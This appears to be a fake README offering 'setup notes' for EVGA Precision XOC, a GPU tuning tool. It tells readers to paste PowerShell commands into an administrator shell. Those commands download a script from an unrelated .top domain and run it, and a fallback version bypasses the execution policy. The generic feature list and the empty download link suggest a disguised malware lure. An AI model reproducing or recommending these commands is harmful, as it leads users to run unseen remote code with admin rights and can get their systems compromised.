# EVGA Precision XOC Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-EVGA%20Precision%20XOC-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download EVGA Precision XOC">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core EVGA Precision XOC features on Windows desktop
- Install and configure EVGA Precision XOC for daily use
- Import, edit, and export with EVGA Precision XOC tools
- Tune settings and profiles inside EVGA Precision XOC
- Integrate EVGA Precision XOC into your existing workflow

## License

MIT. See `LICENSE.txt`.
